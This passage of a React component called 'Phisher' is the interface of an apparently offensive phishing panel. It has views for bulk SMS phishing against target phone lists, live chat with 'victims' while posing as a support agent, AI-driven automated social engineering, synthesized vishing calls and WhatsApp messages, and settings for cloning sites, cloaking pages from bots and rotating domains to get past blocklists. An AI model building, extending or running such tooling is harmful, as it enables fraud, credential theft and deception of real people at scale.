                                            </div>
                                        ))
                                    )}       </div>
                            </div>
                        </div>
                    </div>
                )}

                {/* SMISHING VIEW */}
                {activeTab === 'smishing' && (
                    <div style={{ padding: '40px', height: '100%', overflowY: 'auto' }}>
                        <h1 style={{ margin: '0 0 30px 0', color: '#00d2ff' }}><i className="fas fa-comment-dots"></i> SMISHING OPERATIONS</h1>

                        <div style={{ display: 'grid', gridTemplateColumns: '1.5fr 1fr', gap: '40px' }}>
                            {/* Config */}
                            <div>
                                <div className="cyber-card" style={{ padding: '25px', borderColor: '#00d2ff' }}>
                                    <h3 style={{ marginTop: 0, color: '#00d2ff', borderBottom: '1px solid #333', paddingBottom: '15px' }}>CAMPAIGN SETUP</h3>

                                    {/* PROVIDER SELECTOR */}
                                    <div style={{ display: 'flex', gap: '10px', marginBottom: '20px' }}>
                                        {['adb', 'twilio', 'semaphore'].map(p => (
                                            <button
                                                key={p}
                                                className="cyber-btn"
                                                onClick={() => setSmsProvider(p)}
                                                style={{
                                                    flex: 1,
                                                    background: smsProvider === p ? '#00d2ff' : '#111',
                                                    color: smsProvider === p ? '#000' : '#888',
                                                    border: `1px solid ${smsProvider === p ? '#00d2ff' : '#333'}`
                                                }}
                                            >
                                                {p.toUpperCase()}
                                            </button>
                                        ))}
                                    </div>

                                    {/* CONDITIONAL INPUTS */}
                                    {smsProvider === 'twilio' && (
                                        <div style={{ marginBottom: '20px', padding: '15px', border: '1px solid #333', background: '#080808' }}>
                                            <label style={{ color: '#888', display: 'block', fontSize: '0.8rem' }}>ACCOUNT SID</label>
                                            <input type="text" className="cyber-input" style={{ width: '100%', marginBottom: '10px', borderBottom: '1px solid #333' }}
                                                value={smsConfig.user} onChange={e => setSmsConfig({ ...smsConfig, user: e.target.value })} />

                                            <label style={{ color: '#888', display: 'block', fontSize: '0.8rem' }}>AUTH TOKEN</label>
                                            <input type="password" className="cyber-input" style={{ width: '100%', marginBottom: '10px', borderBottom: '1px solid #333' }}
                                                value={smsConfig.key} onChange={e => setSmsConfig({ ...smsConfig, key: e.target.value })} />

                                            <label style={{ color: '#888', display: 'block', fontSize: '0.8rem' }}>SENDER ID</label>
                                            <input type="text" className="cyber-input" style={{ width: '100%', borderBottom: '1px solid #333' }}
                                                placeholder="+1555..." value={smsConfig.sender} onChange={e => setSmsConfig({ ...smsConfig, sender: e.target.value })} />
                                        </div>
                                    )}

                                    {smsProvider === 'semaphore' && (
                                        <div style={{ marginBottom: '20px', padding: '15px', border: '1px solid #333', background: '#080808' }}>
                                            <label style={{ color: '#888', display: 'block', fontSize: '0.8rem' }}>API KEY</label>
                                            <input type="password" className="cyber-input" style={{ width: '100%', marginBottom: '10px', borderBottom: '1px solid #333' }}
                                                value={smsConfig.key} onChange={e => setSmsConfig({ ...smsConfig, key: e.target.value })} />

                                            <label style={{ color: '#888', display: 'block', fontSize: '0.8rem' }}>SENDER NAME</label>
                                            <input type="text" className="cyber-input" style={{ width: '100%', borderBottom: '1px solid #333' }}
                                                placeholder="SEMAPHORE" value={smsConfig.sender} onChange={e => setSmsConfig({ ...smsConfig, sender: e.target.value })} />
                                        </div>
                                    )}

                                    <label style={{ display: 'block', color: '#888', margin: '10px 0' }}>TARGET LIST (CSV / Comma Separated)</label>
                                    <textarea
                                        className="cyber-input"
                                        style={{ width: '100%', height: '100px', background: '#000', border: '1px solid #333', padding: '15px' }}
                                        placeholder="+15550001, +15550002..."
                                        value={smishNumbers}
                                        onChange={e => setSmishNumbers(e.target.value)}
                                    />

                                    <label style={{ display: 'block', color: '#888', margin: '20px 0 10px' }}>MESSAGE TEMPLATE</label>
                                    <textarea
                                        className="cyber-input"
                                        style={{ width: '100%', height: '80px', background: '#000', border: '1px solid #333', padding: '15px' }}
                                        value={smishMsg}
                                        onChange={e => setSmishMsg(e.target.value)}
                                    />
                                    <small style={{ color: '#666', display: 'block', marginTop: '5px' }}>Variable: <code>{'{lure}'}</code> will be replaced by active URL.</small>

                                    <div style={{ marginTop: '10px', fontSize: '0.8rem', color: '#555' }}>
                                        Characters: {smishMsg.length} | Segments: {Math.ceil(smishMsg.length / 160)}
                                    </div>

                                    <button
                                        className="cyber-btn"
                                        onClick={handleSmishingBlast}
                                        style={{ width: '100%', marginTop: '20px', padding: '15px', background: '#003366', color: '#00d2ff' }}
                                    >
                                        <i className="fas fa-rocket"></i> LAUNCH SMS BLAST ({smsProvider.toUpperCase()})
                                    </button>
                                </div>
                            </div>

                            {/* Preview */}
                            <div>
                                <div style={{ border: '12px solid #222', borderRadius: '30px', background: '#fff', color: '#000', padding: '20px', fontFamily: 'sans-serif', minHeight: '400px', position: 'relative' }}>
                                    <div style={{ textAlign: 'center', color: '#888', fontSize: '0.8rem', marginBottom: '20px' }}>Messages</div>
                                    <div style={{ background: '#e5e5ea', padding: '15px', borderRadius: '15px', fontSize: '0.9rem', maxWidth: '80%' }}>
                                        {smishMsg.replace('{lure}', lureUrl || 'http://bit.ly/secure-login')}
                                    </div>
                                    <div style={{ fontSize: '0.7rem', color: '#aaa', marginTop: '5px' }}>Now</div>

                                    <div style={{ position: 'absolute', bottom: '20px', left: '0', right: '0', textAlign: 'center' }}>
                                        <div style={{ width: '40%', height: '5px', background: '#000', margin: '0 auto', borderRadius: '5px' }}></div>
                                    </div>
                                </div>

                                <div style={{ marginTop: '20px', padding: '15px', background: '#111', border: '1px solid #333' }}>
                                    <h4 style={{ margin: '0 0 10px 0', color: '#666' }}>GATEWAY STATUS</h4>
                                    <div style={{ display: 'flex', alignItems: 'center', gap: '10px', color: '#00ff9d' }}>
                                        <i className="fab fa-android"></i> ADB BRIDGE: <span>ACTIVE</span>
                                    </div>
                                </div>
                            </div>
                        </div>
                    </div>
                )}

                {/* PUPPETEER VIEW */}
                {activeTab === 'puppeteer' && (
                    <div style={{ padding: '0px', height: '100%', display: 'flex' }}>
                        {/* Session List */}
                        <div style={{ width: '300px', borderRight: '1px solid #333', background: '#050505', display: 'flex', flexDirection: 'column' }}>
                            <div style={{ padding: '15px', borderBottom: '1px solid #333', color: '#ff00ff' }}>
                                <h3 style={{ margin: 0, fontSize: '1rem' }}><i className="fas fa-users"></i> ACTIVE VICTIMS</h3>
                            </div>
                            <div style={{ flex: 1, overflowY: 'auto' }}>
                                {Object.values(puppeteerSessions).length === 0 ? (
                                    <div style={{ padding: '20px', color: '#666', textAlign: 'center' }}>No users online</div>
                                ) : (
                                    Object.values(puppeteerSessions).map(s => (
                                        <div
                                            key={s.sid}
                                            onClick={() => setActiveVictimSid(s.sid)}
                                            style={{
                                                padding: '15px',
                                                borderBottom: '1px solid #222',
                                                background: activeVictimSid === s.sid ? '#1a1a1a' : 'transparent',
                                                borderLeft: activeVictimSid === s.sid ? '4px solid #ff00ff' : '4px solid transparent',
                                                cursor: 'pointer'
                                            }}
                                        >
                                            <div style={{ color: '#fff', fontWeight: 'bold' }}>{s.id.substring(0, 8)}...</div>
                                            <div style={{ fontSize: '0.8rem', color: '#888', whiteSpace: 'nowrap', overflow: 'hidden', textOverflow: 'ellipsis' }}>{s.url}</div>
                                            <div style={{ marginTop: '5px', display: 'flex', justifyContent: 'space-between', alignItems: 'center' }}>
                                                <span style={{ fontSize: '0.7rem', color: '#00ff9d' }}>● ONLINE</span>
                                                <span style={{ fontSize: '0.7rem', color: '#666' }}>{s.log.length} msgs</span>
                                            </div>
                                        </div>
                                    ))
                                )}
                            </div>
                        </div>

                        {/* Chat Window */}
                        <div style={{ flex: 1, display: 'flex', flexDirection: 'column', background: '#0a0a0a' }}>
                            {!activeVictimSid ? (
                                <div style={{ flex: 1, display: 'flex', justifyContent: 'center', alignItems: 'center', flexDirection: 'column', color: '#444' }}>
                                    <i className="fas fa-comments" style={{ fontSize: '4rem', marginBottom: '20px' }}></i>
                                    <p>SELECT A VICTIM TO START INTERCEPTION</p>
                                </div>
                            ) : (
                                <>
                                    {/* Header */}
                                    <div style={{ padding: '15px', borderBottom: '1px solid #333', background: '#111', display: 'flex', justifyContent: 'space-between', alignItems: 'center' }}>
                                        <div>
                                            <span style={{ color: '#ff00ff', fontWeight: 'bold' }}>INTERCEPTING: </span>
                                            <span style={{ color: '#fff' }}>{puppeteerSessions[activeVictimSid]?.id}</span>
                                            {config.siren_enabled && (
                                                <span style={{
                                                    marginLeft: '10px',
                                                    background: '#ff00ff',
                                                    color: '#000',
                                                    padding: '2px 8px',
                                                    borderRadius: '4px',
                                                    fontSize: '0.7rem',
                                                    fontWeight: 'bold',
                                                    animation: 'pulse 2s infinite'
                                                }}>
                                                    <i className="fas fa-robot"></i> SIREN AI ACTIVE
                                                </span>
                                            )}
                                        </div>
                                        <div style={{ color: '#888', fontSize: '0.8rem' }}>{puppeteerSessions[activeVictimSid]?.url}</div>
                                    </div>

                                    {/* Messages */}
                                    <div style={{ flex: 1, overflowY: 'auto', padding: '20px', display: 'flex', flexDirection: 'column', gap: '15px' }}>
                                        {puppeteerSessions[activeVictimSid]?.log.map((msg, i) => (
                                            <div
                                                key={i}
                                                style={{
                                                    alignSelf: msg.from === 'admin' ? 'flex-end' : 'flex-start',
                                                    maxWidth: '70%',
                                                    background: msg.from === 'admin' ? '#333' : '#ff00ff',
                                                    color: msg.from === 'admin' ? '#fff' : '#000',
                                                    padding: '10px 15px',
                                                    borderRadius: '4px'
                                                }}
                                            >
                                                <div style={{ whiteSpace: 'pre-wrap' }}>{msg.text}</div>
                                                <div style={{ fontSize: '0.6rem', opacity: 0.7, marginTop: '5px', textAlign: 'right' }}>
                                                    {new Date(msg.timestamp).toLocaleTimeString()}
                                                </div>
                                            </div>
                                        ))}
                                        <div ref={chatEndRef}></div>
                                    </div>

                                    {/* Input */}
                                    <div style={{ padding: '20px', borderTop: '1px solid #333', background: '#111', display: 'flex', gap: '10px' }}>
                                        <input
                                            type="text"
                                            className="cyber-input"
                                            style={{ border: '1px solid #444', flex: 1, padding: '15px' }}
                                            placeholder="Send message as Support Agent..."
                                            value={chatInput}
                                            onChange={e => setChatInput(e.target.value)}
                                            onKeyPress={e => e.key === 'Enter' && sendPuppeteerMsg()}
                                        />
                                        <button
                                            className="cyber-btn"
                                            style={{ background: '#ff00ff', color: '#fff' }}
                                            onClick={sendPuppeteerMsg}
                                        >
                                            SEND <i className="fas fa-paper-plane"></i>
                                        </button>
                                    </div>
                                </>
                            )}
                        </div>
                    </div>
                )}

                {/* VALKYRIE VOICE OPS */}
                {activeTab === 'valkyrie' && (
                    <div style={{ padding: '40px', height: '100%', overflowY: 'auto' }}>
                        <h1 style={{ margin: '0 0 30px 0', color: '#ffbd2e' }}><i className="fas fa-headset"></i> VALKYRIE VOICE OPS</h1>

                        <div style={{ display: 'grid', gridTemplateColumns: '1fr 1fr', gap: '40px' }}>
                            {/* Generator */}
                            <div className="cyber-card" style={{ padding: '25px', borderColor: '#ffbd2e' }}>
                                <h3 style={{ marginTop: 0, color: '#ffbd2e' }}>VOICE SYNTHESIS ENGINE</h3>

                                <label style={{ display: 'block', marginBottom: '10px', color: '#888' }}>Select Voice Model</label>
                                <select
                                    className="cyber-input"
                                    style={{ width: '100%', marginBottom: '20px', background: '#000' }}
                                    value={selectedVoice}
                                    onChange={e => setSelectedVoice(e.target.value)}
                                >
                                    {valkyrieVoices.map(v => (
                                        <option key={v.voice_id} value={v.voice_id}>{v.name} ({v.provider})</option>
                                    ))}
                                </select>

                                <label style={{ display: 'block', marginBottom: '10px', color: '#888' }}>Smart Script Template {chameleonData && <span style={{ color: '#00ff9d' }}>(Context Active: {chameleonData.company})</span>} </label>
                                <select
                                    className="cyber-input"
                                    style={{ width: '100%', marginBottom: '20px', background: '#000', border: '1px solid #ffbd2e' }}
                                    value={selectedTemplate}
                                    onChange={e => handleTemplateSelect(e.target.value)}
                                >
                                    <option value="">-- Custom Script --</option>
                                    {Object.entries(valkyrieTemplates).map(([key, t]) => (
                                        <option key={key} value={key}>{t.name}</option>
                                    ))}
                                </select>

                                <label style={{ display: 'block', marginBottom: '10px', color: '#888' }}>Vishing Script (Auto-Injected)</label>
                                <textarea
                                    className="cyber-input"
                                    style={{ width: '100%', height: '150px', marginBottom: '20px', resize: 'vertical' }}
                                    value={valkyrieText}
                                    onChange={e => setValkyrieText(e.target.value)}
                                />

                                <button
                                    className="cyber-btn"
                                    style={{ width: '100%', background: '#ffbd2e', color: '#000' }}
                                    onClick={handleGenerateAudio}
                                >
                                    <i className="fas fa-wave-square"></i> GENERATE AUDIO
                                </button>
                            </div>

                            {/* Preview & Actions */}
                            <div>
                                <div className="cyber-card" style={{ padding: '25px', marginBottom: '20px' }}>
                                    <h3 style={{ marginTop: 0, color: '#fff' }}>AUDIO PREVIEW</h3>
                                    {audioUrl ? (
                                        <audio controls src={audioUrl} style={{ width: '100%', outline: 'none' }} />
                                    ) : (
                                        <div style={{ padding: '40px', textAlign: 'center', opacity: 0.5, border: '1px dashed #666' }}>
                                            NO AUDIO GENERATED
                                        </div>
                                    )}
                                </div>

                                {audioUrl && (
                                    <div className="cyber-card" style={{ padding: '25px', borderColor: '#ff3333' }}>
                                        <h3 style={{ marginTop: 0, color: '#ff3333' }}>ATTACK VECTORS</h3>
                                        <button className="cyber-btn" style={{ width: '100%', marginBottom: '10px' }} onClick={() => alert("Initiating Twilio Call...")}>
                                            <i className="fas fa-phone-alt"></i> INITIATE CALL (Twilio)
                                        </button>
                                        <button className="cyber-btn" style={{ width: '100%', background: '#25D366', color: '#fff' }} onClick={() => alert("Sending via WhatsApp...")}>
                                            <i className="fab fa-whatsapp"></i> SEND VIA WHATSAPP
                                        </button>
                                    </div>
                                )}
                            </div>
                        </div>
                    </div>
                )}
            </div>

            {/* Same Settings Modal */}
            {
                showSettings && (
                    <div className="modal-overlay">
                        <div className="modal-content cyber-card" style={{ width: '500px', padding: '30px', background: '#0a0a0a' }}>
                            <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center', marginBottom: '20px', borderBottom: '1px solid #333', paddingBottom: '15px' }}>
                                <h2 style={{ margin: 0, color: '#fff' }}>CONFIGURATION</h2>
                                <button onClick={() => setShowSettings(false)} style={{ background: 'none', border: 'none', color: '#fff', fontSize: '1.5rem', cursor: 'pointer' }}>&times;</button>
                            </div>

                            {/* Config Fields */}
                            <div className="form-group" style={{ marginBottom: '15px' }}>
                                <label style={{ color: '#888', display: 'block', marginBottom: '5px' }}>Pinggy Token</label>
                                <input type="text" className="cyber-input" style={{ width: '100%', border: '1px solid #333' }} value={config.pinggy_token} onChange={e => setConfig({ ...config, pinggy_token: e.target.value })} />
                            </div>
                            <div className="form-group" style={{ marginBottom: '15px' }}>
                                <label style={{ color: '#888', display: 'block', marginBottom: '5px' }}>Ngrok Authtoken</label>
                                <input type="password" className="cyber-input" style={{ width: '100%', border: '1px solid #333' }} value={config.ngrok_token} onChange={e => setConfig({ ...config, ngrok_token: e.target.value })} />
                            </div>

                            <hr style={{ borderColor: '#333' }} />


                            {/* Toggles */}
                            <div style={{ margin: '20px 0' }}>
                                <label style={{ display: 'flex', alignItems: 'center', gap: '10px', color: '#00ff9d', marginBottom: '10px', cursor: 'pointer' }}>
                                    <input type="checkbox" checked={vpsMode} onChange={e => setVpsMode(e.target.checked)} /> ENABLE VPS BIND (Ports 80/443)
                                </label>
                                <label style={{ display: 'flex', alignItems: 'center', gap: '10px', color: '#ffbd2e', marginBottom: '10px', cursor: 'pointer' }}>
                                    <input type="checkbox" checked={localMode} onChange={e => setLocalMode(e.target.checked)} /> ENABLE LOCAL DEV (/etc/hosts)
                                </label>
                                <label style={{ display: 'flex', alignItems: 'center', gap: '10px', color: '#00d2ff', marginBottom: '5px', cursor: 'pointer' }}>
                                    <input type="checkbox" checked={cloneMode} onChange={e => setCloneMode(e.target.checked)} /> STRICT_STEALTH (Static Clone)
                                </label>
                                <small style={{ color: '#666', marginLeft: '25px', display: 'block', marginBottom: '15px' }}>High-fidelity cloning via goClone.</small>

                                <label style={{ display: 'flex', alignItems: 'center', gap: '10px', color: '#ff00ff', marginBottom: '5px', cursor: 'pointer' }}>
                                    <input
                                        type="checkbox"
                                        checked={config.siren_enabled || false}
                                        onChange={e => setConfig({ ...config, siren_enabled: e.target.checked })}
                                    />
                                    ENABLE SIREN AI (Auto-Social Engineering)
                                </label>
                                <small style={{ color: '#666', marginLeft: '25px', display: 'block', marginBottom: '15px' }}>Requires OpenAI API Key.</small>

                                <label style={{ display: 'flex', alignItems: 'center', gap: '10px', color: '#00ff00', marginBottom: '5px', cursor: 'pointer' }}>
                                    <input
                                        type="checkbox"
                                        checked={config.medusa_enabled || false}
                                        onChange={e => setConfig({ ...config, medusa_enabled: e.target.checked })}
                                    />
                                    ENABLE MEDUSA CLOAKING (Anti-Bot)
                                </label>
                                <small style={{ color: '#666', marginLeft: '25px', display: 'block' }}>Generates "Safe Links" to filter bots.</small>
                            </div>

                            <div className="form-group" style={{ marginBottom: '15px' }}>
                                <label style={{ color: '#888', display: 'block', marginBottom: '5px' }}>Custom Domain</label>
                                <input type="text" className="cyber-input" placeholder="e.g. login.secure.com" style={{ width: '100%', border: '1px solid #333' }} value={customDomain} onChange={e => setCustomDomain(e.target.value)} />
                            </div>

                            <div className="form-group" style={{ marginBottom: '15px' }}>
                                <label style={{ color: '#888', display: 'block', marginBottom: '5px' }}>OpenAI API Key (for SIREN)</label>
                                <input
                                    type="password"
                                    className="cyber-input"
                                    placeholder="sk-..."
                                    style={{ width: '100%', border: '1px solid #333' }}
                                    value={config.openai_key || ''}
                                    onChange={e => setConfig({ ...config, openai_key: e.target.value })}
                                />
                            </div>

                            <div className="form-group" style={{ marginBottom: '15px' }}>
                                <label style={{ color: '#888', display: 'block', marginBottom: '5px' }}>SOCKS5 Proxy (for Cerberus)</label>
                                <input
                                    type="text"
                                    className="cyber-input"
                                    placeholder="socks5://127.0.0.1:9050"
                                    style={{ width: '100%', border: '1px solid #333' }}
                                    value={config.proxy_url || ''}
                                    onChange={e => setConfig({ ...config, proxy_url: e.target.value })}
                                />
                            </div>

                            <div style={{ marginTop: '20px', padding: '15px', background: '#111', border: '1px solid #333' }}>
                                <label style={{ display: 'flex', alignItems: 'center', gap: '10px', color: '#ffbd2e', marginBottom: '5px', cursor: 'pointer' }}>
                                    <input
                                        type="checkbox"
                                        checked={config.hydra_enabled || false}
                                        onChange={e => setConfig({ ...config, hydra_enabled: e.target.checked })}
                                    />
                                    ENABLE HYDRA (Domain Auto-Rotation)
                                </label>
                                <small style={{ color: '#666', marginLeft: '25px', display: 'block' }}>Automatically rotate domains if banned.</small>
                                {config.hydra_enabled && (
                                    <div style={{ marginTop: '10px', fontSize: '0.8rem', color: '#00ff9d', marginLeft: '25px' }}>
                                        STATUS: <span style={{ fontWeight: 'bold' }}>HEALTHY</span> (Google Safe Browsing: OK)
                                    </div>
                                )}
                            </div>

                            <button className="cyber-btn" style={{ width: '100%', marginTop: '10px' }} onClick={saveSettings}>SAVE SETTINGS</button>
                        </div>
                    </div>
                )
            }

            <style jsx>{`
                .cyber-theme { font-family: 'Courier New', monospace; color: #e0e0e0; }
                .glitch-text { color: #ff3333; text-shadow: 2px 2px 0px #000; letter-spacing: 2px; }
                .cyber-card { background: #0a0a0a; border: 1px solid #333; border-left: 3px solid #ff3333; }
                .cyber-btn { background: #ff3333; color: #000; border: none; font-weight: bold; padding: 10px 20px; cursor: pointer; transition: 0.3s; }
                .cyber-btn:hover { background: #cc0000; color: #fff; box-shadow: 0 0 10px #ff3333; }
                .cyber-btn:disabled { background: #333; color: #666; cursor: not-allowed; box-shadow: none; }
                .cyber-input { background: transparent; border: none; color: #00ff9d; font-family: inherit; padding: 10px; font-size: 1rem; }
                .cyber-input:focus { outline: none; background: rgba(255,255,255,0.05); }
                .cyber-terminal { background: #000; border: 1px solid #333; padding: 15px; font-size: 0.9rem; font-family: monospace; }
                .modal-overlay { position: fixed; top: 0; left: 0; right: 0; bottom: 0; background: rgba(0,0,0,0.85); display: flex; justify-content: center; align-items: center; z-index: 1000; }
                .nav-item:hover { background: #111; }
                
                /* Scrollbar */
                ::-webkit-scrollbar { width: 8px; }
                ::-webkit-scrollbar-track { background: #000; }
                ::-webkit-scrollbar-thumb { background: #333; }
                ::-webkit-scrollbar-thumb:hover { background: #555; }
            `}</style>
        </div >
    );
}

export default Phisher;
